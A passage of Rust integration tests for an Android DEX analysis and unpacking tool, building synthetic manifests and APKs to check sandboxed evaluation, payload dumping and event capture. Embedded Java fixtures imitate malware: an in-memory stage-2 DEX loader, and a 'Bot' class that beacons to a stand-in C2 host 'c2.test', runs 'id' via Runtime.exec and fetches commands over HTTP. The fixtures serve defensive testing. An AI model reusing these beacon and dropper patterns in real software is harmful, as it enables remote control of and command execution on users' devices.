                                .is_some_and(|ext| ext.eq_ignore_ascii_case("dex"))
                    })
        })
        .unwrap_or_else(|| {
            panic!(
                "expected dynamic_dex artifact `runidbg-mem-0x*.dex` in captured_artifacts, got:\n{}",
                run.stdout
            )
        });
    assert_eq!(
        recovered
            .get("size")
            .and_then(dexrs_plugin::json::JsonValue::as_u64),
        Some(stage2_dex.len() as u64),
        "recovered DEX size mismatch"
    );

    // Verify `--dump-artifacts` wrote the recovered DEX to disk matching `stage2_dex` byte-for-byte!
    let dumped_path = recovered
        .get("dumped_path")
        .and_then(dexrs_plugin::json::JsonValue::as_string)
        .expect("expected dumped_path on recovered dynamic_dex artifact");
    let dumped_bytes = std::fs::read(&dumped_path).unwrap_or_else(|e| {
        panic!("failed reading dumped guest-heap DEX `{dumped_path}`: {e}");
    });
    assert_eq!(
        dumped_bytes, stage2_dex,
        "dumped guest-heap DEX `{dumped_path}` must match decrypted stage-2 DEX byte-for-byte"
    );
}

// ---------------------------------------------------------------------------
// Wave 15 Phase 2: Persistent Eval Session Pool, CLI Track #1 Ergonomics,
// and One-Command `dexrs unpack <apk> -o <dir>`
// ---------------------------------------------------------------------------

#[cfg(all(feature = "vm", feature = "server"))]
fn build_synthetic_app_axml(package_name: &str, app_name: &str, min_sdk: u32) -> Vec<u8> {
    const RES_STRING_POOL_TYPE: u16 = 0x0001;
    const RES_XML_TYPE: u16 = 0x0003;
    const RES_XML_START_ELEMENT_TYPE: u16 = 0x0102;
    const RES_XML_END_ELEMENT_TYPE: u16 = 0x0103;
    const RES_XML_RESOURCE_MAP_TYPE: u16 = 0x0180;
    const NO_INDEX: u32 = 0xFFFF_FFFF;
    const TYPE_STRING: u8 = 0x03;
    const TYPE_INT_DEC: u8 = 0x10;
    const ATTR_NAME: u32 = 0x0101_0003;
    const ATTR_MIN_SDK: u32 = 0x0101_020c;

    fn push_hdr(buf: &mut Vec<u8>, ty: u16, hdr: u16, size: u32) {
        buf.extend_from_slice(&ty.to_le_bytes());
        buf.extend_from_slice(&hdr.to_le_bytes());
        buf.extend_from_slice(&size.to_le_bytes());
    }

    let strings = [
        "name",
        "minSdkVersion",
        "manifest",
        "package",
        package_name,
        "uses-sdk",
        "application",
        app_name,
        "http://schemas.android.com/apk/res/android",
    ];
    let mut offsets = Vec::with_capacity(strings.len());
    let mut str_data = Vec::new();
    for s in strings {
        offsets.push(u32::try_from(str_data.len()).unwrap());
        let len = u8::try_from(s.len()).unwrap();
        str_data.push(len);
        str_data.push(len);
        str_data.extend_from_slice(s.as_bytes());
        str_data.push(0);
    }
    while str_data.len() % 4 != 0 {
        str_data.push(0);
    }
    let pool_hdr: u16 = 28;
    let strings_start = u32::from(pool_hdr) + u32::try_from(strings.len()).unwrap() * 4;
    let pool_total = strings_start + u32::try_from(str_data.len()).unwrap();
    let mut pool = Vec::with_capacity(pool_total as usize);
    push_hdr(&mut pool, RES_STRING_POOL_TYPE, pool_hdr, pool_total);
    pool.extend_from_slice(&u32::try_from(strings.len()).unwrap().to_le_bytes());
    pool.extend_from_slice(&0u32.to_le_bytes());
    pool.extend_from_slice(&0x0100u32.to_le_bytes()); // UTF-8
    pool.extend_from_slice(&strings_start.to_le_bytes());
    pool.extend_from_slice(&0u32.to_le_bytes());
    for off in offsets {
        pool.extend_from_slice(&off.to_le_bytes());
    }
    pool.extend_from_slice(&str_data);

    let mut res_map = Vec::with_capacity(16);
    push_hdr(&mut res_map, RES_XML_RESOURCE_MAP_TYPE, 8, 16);
    res_map.extend_from_slice(&ATTR_NAME.to_le_bytes());
    res_map.extend_from_slice(&ATTR_MIN_SDK.to_le_bytes());

    let start_elem = |name_idx: u32, attrs: &[(u32, u32, u32, u8, u32)]| -> Vec<u8> {
        let total = 16 + 20 + u32::try_from(attrs.len()).unwrap() * 20;
        let mut buf = Vec::with_capacity(total as usize);
        push_hdr(&mut buf, RES_XML_START_ELEMENT_TYPE, 16, total);
        buf.extend_from_slice(&1u32.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&name_idx.to_le_bytes());
        buf.extend_from_slice(&20u16.to_le_bytes());
        buf.extend_from_slice(&20u16.to_le_bytes());
        buf.extend_from_slice(&u16::try_from(attrs.len()).unwrap().to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        for &(ns, name, raw, ty, data) in attrs {
            buf.extend_from_slice(&ns.to_le_bytes());
            buf.extend_from_slice(&name.to_le_bytes());
            buf.extend_from_slice(&raw.to_le_bytes());
            buf.extend_from_slice(&8u16.to_le_bytes());
            buf.push(0);
            buf.push(ty);
            buf.extend_from_slice(&data.to_le_bytes());
        }
        buf
    };
    let end_elem = |name_idx: u32| -> Vec<u8> {
        let mut buf = Vec::with_capacity(24);
        push_hdr(&mut buf, RES_XML_END_ELEMENT_TYPE, 16, 24);
        buf.extend_from_slice(&1u32.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&name_idx.to_le_bytes());
        buf
    };

    // <manifest package="...">
    let c1 = start_elem(2, &[(NO_INDEX, 3, 4, TYPE_STRING, 4)]);
    // <uses-sdk android:minSdkVersion="..."/>
    let c2 = start_elem(5, &[(8, 1, NO_INDEX, TYPE_INT_DEC, min_sdk)]);
    let c3 = end_elem(5);
    // <application android:name="..."/>
    let c4 = start_elem(6, &[(8, 0, 7, TYPE_STRING, 7)]);
    let c5 = end_elem(6);
    // </manifest>
    let c6 = end_elem(2);

    let total = 8
        + pool.len()
        + res_map.len()
        + c1.len()
        + c2.len()
        + c3.len()
        + c4.len()
        + c5.len()
        + c6.len();
    let mut out = Vec::with_capacity(total);
    push_hdr(&mut out, RES_XML_TYPE, 8, u32::try_from(total).unwrap());
    out.extend_from_slice(&pool);
    out.extend_from_slice(&res_map);
    out.extend_from_slice(&c1);
    out.extend_from_slice(&c2);
    out.extend_from_slice(&c3);
    out.extend_from_slice(&c4);
    out.extend_from_slice(&c5);
    out.extend_from_slice(&c6);
    out
}

/// Synthetic manifest with an `Application` and one `<activity android:name="...">`.
#[cfg(all(feature = "vm", feature = "server"))]
fn build_synthetic_app_activity_axml(
    package_name: &str,
    app_name: &str,
    activity_name: &str,
    min_sdk: u32,
) -> Vec<u8> {
    const RES_STRING_POOL_TYPE: u16 = 0x0001;
    const RES_XML_TYPE: u16 = 0x0003;
    const RES_XML_START_ELEMENT_TYPE: u16 = 0x0102;
    const RES_XML_END_ELEMENT_TYPE: u16 = 0x0103;
    const RES_XML_RESOURCE_MAP_TYPE: u16 = 0x0180;
    const NO_INDEX: u32 = 0xFFFF_FFFF;
    const TYPE_STRING: u8 = 0x03;
    const TYPE_INT_DEC: u8 = 0x10;
    const ATTR_NAME: u32 = 0x0101_0003;
    const ATTR_MIN_SDK: u32 = 0x0101_020c;

    fn push_hdr(buf: &mut Vec<u8>, ty: u16, hdr: u16, size: u32) {
        buf.extend_from_slice(&ty.to_le_bytes());
        buf.extend_from_slice(&hdr.to_le_bytes());
        buf.extend_from_slice(&size.to_le_bytes());
    }

    let strings = [
        "name",
        "minSdkVersion",
        "manifest",
        "package",
        package_name,
        "uses-sdk",
        "application",
        app_name,
        "http://schemas.android.com/apk/res/android",
        "activity",
        activity_name,
    ];
    let mut offsets = Vec::with_capacity(strings.len());
    let mut str_data = Vec::new();
    for s in strings {
        offsets.push(u32::try_from(str_data.len()).unwrap());
        let len = u8::try_from(s.len()).unwrap();
        str_data.push(len);
        str_data.push(len);
        str_data.extend_from_slice(s.as_bytes());
        str_data.push(0);
    }
    while str_data.len() % 4 != 0 {
        str_data.push(0);
    }
    let pool_hdr: u16 = 28;
    let strings_start = u32::from(pool_hdr) + u32::try_from(strings.len()).unwrap() * 4;
    let pool_total = strings_start + u32::try_from(str_data.len()).unwrap();
    let mut pool = Vec::with_capacity(pool_total as usize);
    push_hdr(&mut pool, RES_STRING_POOL_TYPE, pool_hdr, pool_total);
    pool.extend_from_slice(&u32::try_from(strings.len()).unwrap().to_le_bytes());
    pool.extend_from_slice(&0u32.to_le_bytes());
    pool.extend_from_slice(&0x0100u32.to_le_bytes()); // UTF-8
    pool.extend_from_slice(&strings_start.to_le_bytes());
    pool.extend_from_slice(&0u32.to_le_bytes());
    for off in offsets {
        pool.extend_from_slice(&off.to_le_bytes());
    }
    pool.extend_from_slice(&str_data);

    let mut res_map = Vec::with_capacity(16);
    push_hdr(&mut res_map, RES_XML_RESOURCE_MAP_TYPE, 8, 16);
    res_map.extend_from_slice(&ATTR_NAME.to_le_bytes());
    res_map.extend_from_slice(&ATTR_MIN_SDK.to_le_bytes());

    let start_elem = |name_idx: u32, attrs: &[(u32, u32, u32, u8, u32)]| -> Vec<u8> {
        let total = 16 + 20 + u32::try_from(attrs.len()).unwrap() * 20;
        let mut buf = Vec::with_capacity(total as usize);
        push_hdr(&mut buf, RES_XML_START_ELEMENT_TYPE, 16, total);
        buf.extend_from_slice(&1u32.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&name_idx.to_le_bytes());
        buf.extend_from_slice(&20u16.to_le_bytes());
        buf.extend_from_slice(&20u16.to_le_bytes());
        buf.extend_from_slice(&u16::try_from(attrs.len()).unwrap().to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        for &(ns, name, raw, ty, data) in attrs {
            buf.extend_from_slice(&ns.to_le_bytes());
            buf.extend_from_slice(&name.to_le_bytes());
            buf.extend_from_slice(&raw.to_le_bytes());
            buf.extend_from_slice(&8u16.to_le_bytes());
            buf.push(0);
            buf.push(ty);
            buf.extend_from_slice(&data.to_le_bytes());
        }
        buf
    };
    let end_elem = |name_idx: u32| -> Vec<u8> {
        let mut buf = Vec::with_capacity(24);
        push_hdr(&mut buf, RES_XML_END_ELEMENT_TYPE, 16, 24);
        buf.extend_from_slice(&1u32.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&name_idx.to_le_bytes());
        buf
    };

    // <manifest package="...">
    let c1 = start_elem(2, &[(NO_INDEX, 3, 4, TYPE_STRING, 4)]);
    // <uses-sdk android:minSdkVersion="..."/> (self-closing)
    let c2 = start_elem(5, &[(8, 1, NO_INDEX, TYPE_INT_DEC, min_sdk)]);
    let c3 = end_elem(5);
    // <application android:name="...">
    let c4 = start_elem(6, &[(8, 0, 7, TYPE_STRING, 7)]);
    // <activity android:name="..."/>
    let c5 = start_elem(9, &[(8, 0, 10, TYPE_STRING, 10)]);
    let c6 = end_elem(9);
    let c7 = end_elem(6);
    // </manifest>
    let c8 = end_elem(2);

    let total = 8
        + pool.len()
        + res_map.len()
        + c1.len()
        + c2.len()
        + c3.len()
        + c4.len()
        + c5.len()
        + c6.len()
        + c7.len()
        + c8.len();
    let mut out = Vec::with_capacity(total);
    push_hdr(&mut out, RES_XML_TYPE, 8, u32::try_from(total).unwrap());
    out.extend_from_slice(&pool);
    out.extend_from_slice(&res_map);
    out.extend_from_slice(&c1);
    out.extend_from_slice(&c2);
    out.extend_from_slice(&c3);
    out.extend_from_slice(&c4);
    out.extend_from_slice(&c5);
    out.extend_from_slice(&c6);
    out.extend_from_slice(&c7);
    out.extend_from_slice(&c8);
    out
}

#[cfg(all(feature = "vm", feature = "server"))]
fn build_synthetic_app_providers_axml(
    package_name: &str,
    app_name: &str,
    providers: &[(&str, i32)],
    min_sdk: u32,
) -> Vec<u8> {
    // Same chunk layout as `build_synthetic_app_activity_axml`, with `<provider>`
    // elements carrying `android:name` and `android:initOrder`.
    const RES_STRING_POOL_TYPE: u16 = 0x0001;
    const RES_XML_TYPE: u16 = 0x0003;
    const RES_XML_START_ELEMENT_TYPE: u16 = 0x0102;
    const RES_XML_END_ELEMENT_TYPE: u16 = 0x0103;
    const RES_XML_RESOURCE_MAP_TYPE: u16 = 0x0180;
    const NO_INDEX: u32 = 0xFFFF_FFFF;
    const TYPE_STRING: u8 = 0x03;
    const TYPE_INT_DEC: u8 = 0x10;
    const ATTR_NAME: u32 = 0x0101_0003;
    const ATTR_MIN_SDK: u32 = 0x0101_020c;
    const NS_ANDROID_IDX: u32 = 9;
    const ATTR_INIT_ORDER_IDX: u32 = 2;

    fn push_hdr(buf: &mut Vec<u8>, ty: u16, hdr: u16, size: u32) {
        buf.extend_from_slice(&ty.to_le_bytes());
        buf.extend_from_slice(&hdr.to_le_bytes());
        buf.extend_from_slice(&size.to_le_bytes());
    }

    let mut strings: Vec<String> = vec![
        "name".to_owned(),
        "minSdkVersion".to_owned(),
        "initOrder".to_owned(),
        "manifest".to_owned(),
        "package".to_owned(),
        package_name.to_owned(),
        "uses-sdk".to_owned(),
        "application".to_owned(),
        app_name.to_owned(),
        "http://schemas.android.com/apk/res/android".to_owned(),
        "provider".to_owned(),
    ];
    let mut provider_name_idx = Vec::with_capacity(providers.len());
    for (name, _) in providers {
        let idx = u32::try_from(strings.len()).unwrap();
        strings.push((*name).to_owned());
        provider_name_idx.push(idx);
    }

    let mut offsets = Vec::with_capacity(strings.len());
    let mut str_data = Vec::new();
    for s in &strings {
        offsets.push(u32::try_from(str_data.len()).unwrap());
        let len = u8::try_from(s.len()).unwrap();
        str_data.push(len);
        str_data.push(len);
        str_data.extend_from_slice(s.as_bytes());
        str_data.push(0);
    }
    while str_data.len() % 4 != 0 {
        str_data.push(0);
    }
    let pool_hdr: u16 = 28;
    let strings_start = u32::from(pool_hdr) + u32::try_from(strings.len()).unwrap() * 4;
    let pool_total = strings_start + u32::try_from(str_data.len()).unwrap();
    let mut pool = Vec::with_capacity(pool_total as usize);
    push_hdr(&mut pool, RES_STRING_POOL_TYPE, pool_hdr, pool_total);
    pool.extend_from_slice(&u32::try_from(strings.len()).unwrap().to_le_bytes());
    pool.extend_from_slice(&0u32.to_le_bytes());
    pool.extend_from_slice(&0x0100u32.to_le_bytes()); // UTF-8
    pool.extend_from_slice(&strings_start.to_le_bytes());
    pool.extend_from_slice(&0u32.to_le_bytes());
    for off in offsets {
        pool.extend_from_slice(&off.to_le_bytes());
    }
    pool.extend_from_slice(&str_data);

    let mut res_map = Vec::with_capacity(16);
    push_hdr(&mut res_map, RES_XML_RESOURCE_MAP_TYPE, 8, 16);
    res_map.extend_from_slice(&ATTR_NAME.to_le_bytes());
    res_map.extend_from_slice(&ATTR_MIN_SDK.to_le_bytes());

    let start_elem = |name_idx: u32, attrs: &[(u32, u32, u32, u8, u32)]| -> Vec<u8> {
        let total = 16 + 20 + u32::try_from(attrs.len()).unwrap() * 20;
        let mut buf = Vec::with_capacity(total as usize);
        push_hdr(&mut buf, RES_XML_START_ELEMENT_TYPE, 16, total);
        buf.extend_from_slice(&1u32.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&name_idx.to_le_bytes());
        buf.extend_from_slice(&20u16.to_le_bytes());
        buf.extend_from_slice(&20u16.to_le_bytes());
        buf.extend_from_slice(&u16::try_from(attrs.len()).unwrap().to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        for &(ns, name, raw, ty, data) in attrs {
            buf.extend_from_slice(&ns.to_le_bytes());
            buf.extend_from_slice(&name.to_le_bytes());
            buf.extend_from_slice(&raw.to_le_bytes());
            buf.extend_from_slice(&8u16.to_le_bytes());
            buf.push(0);
            buf.push(ty);
            buf.extend_from_slice(&data.to_le_bytes());
        }
        buf
    };
    let end_elem = |name_idx: u32| -> Vec<u8> {
        let mut buf = Vec::with_capacity(24);
        push_hdr(&mut buf, RES_XML_END_ELEMENT_TYPE, 16, 24);
        buf.extend_from_slice(&1u32.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&name_idx.to_le_bytes());
        buf
    };

    let mut chunks: Vec<Vec<u8>> = vec![
        // <manifest package="...">
        start_elem(3, &[(NO_INDEX, 4, 5, TYPE_STRING, 5)]),
        // <uses-sdk android:minSdkVersion="..."/>
        start_elem(6, &[(NS_ANDROID_IDX, 1, NO_INDEX, TYPE_INT_DEC, min_sdk)]),
        end_elem(6),
        // <application android:name="...">
        start_elem(7, &[(NS_ANDROID_IDX, 0, 8, TYPE_STRING, 8)]),
    ];
    for ((_, order), name_idx) in providers.iter().zip(provider_name_idx.iter().copied()) {
        let order_bits = u32::from_ne_bytes(order.to_ne_bytes());
        chunks.push(start_elem(
            10,
            &[
                (NS_ANDROID_IDX, 0, name_idx, TYPE_STRING, name_idx),
                (
                    NS_ANDROID_IDX,
                    ATTR_INIT_ORDER_IDX,
                    NO_INDEX,
                    TYPE_INT_DEC,
                    order_bits,
                ),
            ],
        ));
        chunks.push(end_elem(10));
    }
    chunks.push(end_elem(7));
    chunks.push(end_elem(3));

    let total = 8 + pool.len() + res_map.len() + chunks.iter().map(Vec::len).sum::<usize>();
    let mut out = Vec::with_capacity(total);
    push_hdr(&mut out, RES_XML_TYPE, 8, u32::try_from(total).unwrap());
    out.extend_from_slice(&pool);
    out.extend_from_slice(&res_map);
    for chunk in &chunks {
        out.extend_from_slice(chunk);
    }
    out
}

#[cfg(all(feature = "vm", feature = "server"))]
#[test]
fn eval_cli_unpack_runs_declared_providers_by_init_order_before_application_on_create() {
    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for dexrs unpack provider-order test");
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-unpack-provider-order");
    let stage2_dex = build_single_int_return_dex(0x0bad_cafe);
    let Some(stage1_dex_path) = compile_java_to_dex(
        &scratch,
        "provider-order-dex",
        "OrderApp.java",
        r#"
package pkg;

import android.app.Application;
import android.content.ContentProvider;
import android.content.ContentValues;
import android.database.Cursor;
import android.net.Uri;
import dalvik.system.InMemoryDexClassLoader;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.nio.ByteBuffer;

class State {
    static int highRan;
    static int lowRan;
    static boolean highBeforeLow;
}

class HighProvider extends ContentProvider {
    @Override public boolean onCreate() {
        State.highRan = 1;
        return true;
    }
    @Override public Cursor query(Uri u, String[] p, String s, String[] a, String o) { return null; }
    @Override public String getType(Uri u) { return null; }
    @Override public Uri insert(Uri u, ContentValues v) { return null; }
    @Override public int delete(Uri u, String s, String[] a) { return 0; }
    @Override public int update(Uri u, ContentValues v, String s, String[] a) { return 0; }
}

class LowProvider extends ContentProvider {
    @Override public boolean onCreate() {
        if (State.highRan == 1) State.highBeforeLow = true;
        State.lowRan = 1;
        return true;
    }
    @Override public Cursor query(Uri u, String[] p, String s, String[] a, String o) { return null; }
    @Override public String getType(Uri u) { return null; }
    @Override public Uri insert(Uri u, ContentValues v) { return null; }
    @Override public int delete(Uri u, String s, String[] a) { return 0; }
    @Override public int update(Uri u, ContentValues v, String s, String[] a) { return 0; }
}

public class OrderApp extends Application {
    @Override public void onCreate() {
        if (!State.highBeforeLow) return;
        try {
            InputStream in = getAssets().open("stage2.dex");
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            byte[] buf = new byte[512];
            int n;
            while ((n = in.read(buf)) > 0) {
                baos.write(buf, 0, n);
            }
            in.close();
            new InMemoryDexClassLoader(
                ByteBuffer.wrap(baos.toByteArray()), OrderApp.class.getClassLoader());
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    let stage1_dex = std::fs::read(&stage1_dex_path).unwrap();
    // Declared Low first with a lower initOrder: Android runs High (100) before Low (50).
    let axml = build_synthetic_app_providers_axml(
        "com.test.providers",
        "pkg.OrderApp",
        &[("pkg.LowProvider", 50), ("pkg.HighProvider", 100)],
        26,
    );
    let apk_path = scratch.join("providers.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &stage1_dex),
            (b"AndroidManifest.xml", &axml),
            (b"assets/stage2.dex", &stage2_dex),
        ]),
    )
    .unwrap();

    let out_dir = scratch.join("out");
    let run = dexrs([
        "unpack",
        apk_path.to_str().unwrap(),
        "-o",
        out_dir.to_str().unwrap(),
        "--no-jdk-helper",
        "--run-on-create",
        "--entry",
        "application",
    ]);
    assert_eq!(
        run.code, 0,
        "providers must run before Application.onCreate; stderr: {}\nstdout: {}",
        run.stderr, run.stdout
    );
    let dumped = out_dir.join("00_dynamic_dex_in-memory-dex-0.dex");
    assert!(dumped.is_file(), "missing stage-2 payload\n{}", run.stdout);
    assert_eq!(std::fs::read(&dumped).unwrap(), stage2_dex);

    let report_text = std::fs::read_to_string(out_dir.join("unpack-report.json")).unwrap();
    let report = dexrs_plugin::json::JsonValue::parse_compact(&report_text).unwrap();
    let methods: Vec<String> = report
        .get("phases")
        .map(|v| {
            v.items()
                .iter()
                .filter_map(|p| {
                    p.get("method")
                        .and_then(dexrs_plugin::json::JsonValue::as_string)
                })
                .collect()
        })
        .unwrap_or_default();
    let high_pos = methods
        .iter()
        .position(|m| m.contains("HighProvider;->onCreate"))
        .expect("HighProvider phase recorded");
    let low_pos = methods
        .iter()
        .position(|m| m.contains("LowProvider;->onCreate"))
        .expect("LowProvider phase recorded");
    let app_pos = methods
        .iter()
        .position(|m| m.contains("OrderApp;->onCreate"))
        .expect("OrderApp phase recorded");
    assert!(
        high_pos < low_pos && low_pos < app_pos,
        "expected HighProvider < LowProvider < OrderApp, phases: {methods:?}"
    );
}

#[cfg(all(feature = "vm", feature = "server"))]
#[test]
fn eval_cli_persistent_session_open_call_close_persists_state_and_closes_cleanly() {
    use dexrs::commands::CliHookFactory;
    use dexrs::jdkhelper::JdkChoice;
    use dexrs_plugin::{EvalArtifactKind, EvalEventKind, EvalStatus, WireValue};
    use dexrs_server::{
        DiskCache, EvalMethodTarget, EvalSessionCallParams, EvalSessionOpenParams, ProjectManager,
        ProjectSpec,
    };
    use std::sync::Arc;
    use std::sync::atomic::AtomicBool;

    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for persistent eval session test");
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-w15-persistent-session");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "session-dex",
        "SessionState.java",
        r#"
package pkg;

import android.content.Context;
import android.content.SharedPreferences;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.net.InetAddress;

public class SessionState {
    private static String secret = "unset";

    private static Context currentContext() throws Exception {
        Class<?> at = Class.forName("android.app.ActivityThread");
        return (Context) at.getMethod("currentApplication").invoke(null);
    }

    public static String stepOne(String token) throws Exception {
        secret = "tok:" + token;
        Context ctx = currentContext();
        SharedPreferences prefs = ctx.getSharedPreferences("state_prefs", 0);
        prefs.edit().putString("k", "pref:" + token).apply();
        File f = new File(ctx.getFilesDir(), "note.txt");
        FileOutputStream fos = new FileOutputStream(f);
        fos.write(("vfs:" + token).getBytes("UTF-8"));
        fos.close();
        InetAddress.getByName("session.c2.test");
        return "written";
    }

    public static String stepTwo() throws Exception {
        Context ctx = currentContext();
        SharedPreferences prefs = ctx.getSharedPreferences("state_prefs", 0);
        String pv = prefs.getString("k", "missing");
        File f = new File(ctx.getFilesDir(), "note.txt");
        FileInputStream fis = new FileInputStream(f);
        byte[] buf = new byte[64];
        int n = fis.read(buf);
        fis.close();
        String fv = new String(buf, 0, n, "UTF-8");
        return secret + "|" + pv + "|" + fv;
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    let dex_bytes = std::fs::read(&dex_path).unwrap();
    let axml = build_synthetic_pkg_axml("com.example.session", 26);
    let apk_path = scratch.join("session.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &dex_bytes),
            (b"AndroidManifest.xml", &axml),
        ]),
    )
    .unwrap();

    let mgr = ProjectManager::new(
        DiskCache::new(scratch.join("cache")),
        Arc::new(CliHookFactory::new(JdkChoice::Off)),
    )
    .unwrap();
    let mut spec = ProjectSpec::new(&apk_path);
    spec.project_file = Some(scratch.join("session.dexrs-project.json"));
    let summary = mgr.open_project(spec).unwrap();
    let cancel = AtomicBool::new(false);

    // 1. Open persistent session.
    let opened = mgr
        .eval_session_open(&summary.id, EvalSessionOpenParams::default(), &cancel)
        .expect("eval_session_open should succeed");
    assert!(!opened.session_id.is_empty());
    assert!(opened.setup_reports.is_empty());

    // 2. Call 1: mutate static + SharedPreferences + VFS file + emit DNS event.
    let rep1 = mgr
        .eval_session_call(
            &opened.session_id,
            EvalSessionCallParams {
                target: EvalMethodTarget::FullDescriptor(
                    "Lpkg/SessionState;->stepOne(Ljava/lang/String;)Ljava/lang/String;".to_owned(),
                ),
                args: vec![WireValue::string("alpha42")],
                use_jdk_helper: false,
                ..EvalSessionCallParams::default()
            },
            &cancel,
        )
        .expect("call 1 should succeed");
    assert_eq!(rep1.response.status, EvalStatus::Returned, "{rep1:?}");
    assert_eq!(rep1.response.value, Some(WireValue::string("written")));
    assert!(
        rep1.events
            .iter()
            .any(|e| e.kind == EvalEventKind::DnsLookup && e.target.as_ref() == "session.c2.test"),
        "expected dns_lookup event in call 1: {:?}",
        rep1.events
    );

    // 3. Call 2: read persisted static, SharedPreferences, and VFS file!
    let rep2 = mgr
        .eval_session_call(
            &opened.session_id,
            EvalSessionCallParams {
                target: EvalMethodTarget::FullDescriptor(
                    "Lpkg/SessionState;->stepTwo()Ljava/lang/String;".to_owned(),
                ),
                use_jdk_helper: false,
                ..EvalSessionCallParams::default()
            },
            &cancel,
        )
        .expect("call 2 should succeed");
    assert_eq!(rep2.response.status, EvalStatus::Returned, "{rep2:?}");
    assert_eq!(
        rep2.response.value,
        Some(WireValue::string("tok:alpha42|pref:alpha42|vfs:alpha42")),
        "static, SharedPreferences, and VFS state must persist across session calls"
    );

    // 4. Close session: verify total_calls == 2, closed == true, artifacts & events returned!
    let closed = mgr
        .eval_session_close(&opened.session_id)
        .expect("eval_session_close should succeed");
    assert!(closed.closed);
    assert_eq!(closed.total_calls, 2);
    assert!(closed.total_fuel > 0);
    assert!(
        closed
            .artifacts
            .iter()
            .any(|a| a.kind == EvalArtifactKind::VfsFile && a.path.ends_with("note.txt")),
        "expected persisted VFS file in close artifacts: {:?}",
        closed.artifacts
    );
    assert!(
        closed
            .events
            .iter()
            .any(|e| e.kind == EvalEventKind::DnsLookup && e.target.as_ref() == "session.c2.test"),
        "expected session events on close: {:?}",
        closed.events
    );

    // 5. Calling or closing after close must error cleanly.
    let err_call = mgr
        .eval_session_call(
            &opened.session_id,
            EvalSessionCallParams {
                target: EvalMethodTarget::FullDescriptor(
                    "Lpkg/SessionState;->stepTwo()Ljava/lang/String;".to_owned(),
                ),
                use_jdk_helper: false,
                ..EvalSessionCallParams::default()
            },
            &cancel,
        )
        .expect_err("calling a closed session must fail");
    assert!(
        err_call.to_string().contains("unknown") || err_call.to_string().contains("expired"),
        "unexpected post-close error: {err_call}"
    );
    assert!(
        mgr.eval_session_close(&opened.session_id).is_err(),
        "double-closing a session must fail cleanly"
    );
}

#[cfg(all(feature = "vm", feature = "server"))]
#[test]
fn eval_cli_context_new_arg_c2_sinks_capture_call_and_mock_http() {
    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for C2 sinks + new/context CLI test");
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-w15-c2-sinks-cli");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "bot-dex",
        "Bot.java",
        r#"
package pkg;

import android.content.Context;
import android.util.Base64;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.InetAddress;
import java.net.URL;

public class Bot {
    private final String tag;

    public Bot() {
        this.tag = "bot-v1";
    }

    public String beacon(Context ctx) throws Exception {
        byte[] decoded = Base64.decode("Y21kLXRva2Vu", 0);
        String tok = new String(decoded, "UTF-8");

        InetAddress.getByName("c2.test");
        Runtime.getRuntime().exec("id");

        URL url = new URL("https://c2.test/cmd");
        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
        conn.setRequestMethod("GET");
        int code = conn.getResponseCode();
        InputStream in = conn.getInputStream();
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        byte[] buf = new byte[128];
        int n;
        while ((n = in.read(buf)) > 0) {
            baos.write(buf, 0, n);
        }
        in.close();
        String body = new String(baos.toByteArray(), "UTF-8");
        return this.tag + "|" + ctx.getPackageName() + "|" + tok + "|" + code + "|" + body;
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    let dex_bytes = std::fs::read(&dex_path).unwrap();
    let axml = build_synthetic_pkg_axml("com.test.bot", 26);
    let apk_path = scratch.join("bot.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &dex_bytes),
            (b"AndroidManifest.xml", &axml),
        ]),
    )
    .unwrap();

    // Run with `--arg new:Lpkg/Bot; --arg context:` + `--capture-call` + `--mock-http` (NO overlay!).
    let run = dexrs([
        "eval",
        apk_path.to_str().unwrap(),
        "--method",
        "Lpkg/Bot;->beacon(Landroid/content/Context;)Ljava/lang/String;",
        "--arg",
        "new:Lpkg/Bot;",
        "--arg",
        "context:",
        "--capture-call",
        "Base64.decode",
        "--mock-http",
